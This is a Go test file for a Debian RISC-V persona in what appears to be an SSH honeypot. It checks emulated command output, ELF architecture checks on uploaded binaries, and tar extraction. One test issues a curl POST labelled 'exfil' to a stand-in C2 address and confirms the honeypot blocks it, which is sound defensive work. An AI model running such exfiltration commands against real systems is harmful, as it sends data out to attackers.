package debianriscv

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"io/fs"
	"os"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/mount"
	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

func newTestEnv(t *testing.T) *Env {
	t.Helper()
	e, err := New(map[string]*vfs.Node{
		"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root", Size: 4096},
	}, Config{Hostname: "rv64-test"})
	if err != nil {
		t.Fatalf("New(): %v", err)
	}
	return e
}

func runShell(t *testing.T, e *Env, user, cmd string) (stdout, stderr string, exit int) {
	t.Helper()
	usr, _ := e.LookupPersonaUser(user)
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: usr.Name, Group: usr.Group}
	sh := shell.New(fsys, 1200, usr.Home, e.InitialEnv(usr.Name))
	var outBuf, errBuf bytes.Buffer
	sh.Stdin = strings.NewReader("")
	sh.Stdout = &outBuf
	sh.Stderr = &errBuf
	sh.Cmds = e.Commands()
	code := sh.RunCommand(t.Context(), cmd)
	return outBuf.String(), errBuf.String(), code
}

func TestDebianRISCVPersonaAndCommands(t *testing.T) {
	e := newTestEnv(t)

	tests := []struct {
		name    string
		user    string
		cmd     string
		wantOut string
		wantErr string
		code    int
	}{
		{"uname -a", "root", "uname -a", "Linux rv64-test 6.12.27-riscv64 #1 SMP Debian 6.12.27-1 (2025-05-06) riscv64 GNU/Linux", "", 0},
		{"arch", "root", "arch", "riscv64\n", "", 0},
		{"nproc", "root", "nproc", "4\n", "", 0},
		{"lscpu", "root", "lscpu", "SiFive U74-MC", "", 0},
		{"lsblk", "root", "lsblk", "mmcblk0p2", "", 0},
		{"free -h", "root", "free -h", "7.7Gi", "", 0},
		{"cpuinfo", "root", "cat /proc/cpuinfo", "rv64imafdc", "", 0},
		{"dt model", "root", "cat /proc/device-tree/model", "StarFive VisionFive 2", "", 0},
		{"os-release", "root", "cat /etc/os-release", "Debian GNU/Linux 13 (trixie)", "", 0},
		{"ip addr", "root", "ip a", "10.24.6.18/24", "", 0},
		{"ss", "root", "ss -tulpn", "sshd", "", 0},
		{"ps aux", "root", "ps aux", "/sbin/init", "", 0},
		{"systemctl", "root", "systemctl status ssh", "OpenBSD Secure Shell server", "", 0},
		{"dpkg arch", "root", "dpkg --print-architecture", "riscv64\n", "", 0},
		{"dpkg list", "root", "dpkg -l", "base-files", "", 0},
		{"dmesg root", "root", "dmesg", "OpenSBI v1.5", "", 0},
		{"dmesg nonroot", "ops", "dmesg", "", "Operation not permitted", 1},
		{"file bash", "root", "file /usr/bin/bash", "UCB RISC-V", "", 0},
		{"apt update root", "root", "apt update", "trixie InRelease", "", 0},
		{"apt update nonroot", "ops", "apt update", "", "Permission denied", 100},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			out, errOut, code := runShell(t, e, tc.user, tc.cmd)
			if code != tc.code {
				t.Errorf("exit = %d, want %d (stdout=%q stderr=%q)", code, tc.code, out, errOut)
			}
			if tc.wantOut != "" && !strings.Contains(out, tc.wantOut) {
				t.Errorf("stdout = %q, want substring %q", out, tc.wantOut)
			}
			if tc.wantErr != "" && !strings.Contains(errOut, tc.wantErr) {
				t.Errorf("stderr = %q, want substring %q", errOut, tc.wantErr)
			}
		})
	}
}

func TestAcceptsELF(t *testing.T) {
	e := newTestEnv(t)

	rv64 := make([]byte, 32)
	copy(rv64, "\x7fELF\x02\x01\x01")
	rv64[18] = 243 // EM_RISCV (little-endian)
	if ok, _ := e.ValidateELF(rv64, "./bot"); !ok {
		t.Error("ValidateELF(riscv64) = false, want true")
	}

	x86 := make([]byte, 32)
	copy(x86, "\x7fELF\x02\x01\x01")
	x86[18] = 62 // EM_X86_64
	if ok, msg := e.ValidateELF(x86, "./bot"); ok || !strings.Contains(msg, "Exec format error") {
		t.Errorf("ValidateELF(x86_64) = (%v, %q), want false + Exec format error", ok, msg)
	}

	rv32 := make([]byte, 32)
	copy(rv32, "\x7fELF\x01\x01\x01")
	rv32[18] = 243 // 32-bit RISC-V
	if ok, _ := e.ValidateELF(rv32, "./bot"); ok {
		t.Error("ValidateELF(riscv32) = true, want false")
	}
}

func TestGNUTarAndOutboundPostBlock(t *testing.T) {
	e := newTestEnv(t)
	var blocked []string
	e.OnOutbound = func(tool string, _ []string) {
		blocked = append(blocked, tool)
	}

	usr, _ := e.LookupPersonaUser("root")
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: usr.Name, Group: usr.Group}

	// Write a gzipped tar archive into /tmp/pkg.tgz and extract with GNU flags.
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	payload := []byte("hello from riscv gnu tar\n")
	if err := tw.WriteHeader(&tar.Header{Name: "sub/msg.txt", Mode: 0o644, Size: int64(len(payload)), Typeflag: tar.TypeReg}); err != nil {
		t.Fatal(err)
	}
	if _, err := tw.Write(payload); err != nil {
		t.Fatal(err)
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	if err := fsys.WriteFile("/tmp/pkg.tgz", buf.Bytes(), 0o644, false); err != nil {
		t.Fatal(err)
	}

	sh := shell.New(fsys, 1200, "/tmp", e.InitialEnv("root"))
	var outBuf, errBuf bytes.Buffer
	sh.Stdin = strings.NewReader("")
	sh.Stdout = &outBuf
	sh.Stderr = &errBuf
	sh.Cmds = e.Commands()
	if code := sh.RunCommand(t.Context(), "tar --extract --gzip --file=/tmp/pkg.tgz -C /tmp && cat /tmp/sub/msg.txt"); code != 0 {
		t.Fatalf("tar extract failed code=%d stderr=%q", code, errBuf.String())
	}
	if !strings.Contains(outBuf.String(), "hello from riscv gnu tar") {
		t.Errorf("extracted output = %q", outBuf.String())
	}

	if code := sh.RunCommand(t.Context(), "curl -s -X POST -d 'exfil=1' http://198.51.100.1/c2"); code != 0 {
		t.Errorf("curl POST exit = %d, want 0", code)
	}
	if len(blocked) != 1 || blocked[0] != "curl-post" {
		t.Errorf("blocked outbound = %v, want [curl-post]", blocked)
	}
}

func TestRealDebianRISCVBaseImage(t *testing.T) {
	mountsPath := os.Getenv("CONFUSSHION_DEBIAN_RISCV_BASE")
	if mountsPath == "" {
		t.Skip("set CONFUSSHION_DEBIAN_RISCV_BASE to test against real Debian 13 riscv64 base.mounts")
	}
	tree, err := mount.Load(mountsPath)
	if err != nil {
		t.Fatalf("mount.Load(%s): %v", mountsPath, err)
	}
	defer tree.Close() //nolint:errcheck // test cleanup

	e, err := New(tree.Nodes, Config{})
	if err != nil {
		t.Fatalf("New(): %v", err)
	}
	out, _, code := runShell(t, e, "root", "dpkg -l | grep bash && file /usr/bin/bash && cat /etc/debian_version")
	if code != 0 || !strings.Contains(out, "bash") || !strings.Contains(out, "UCB RISC-V") {
		t.Fatalf("real image check code=%d out=%q", code, out)
	}
}
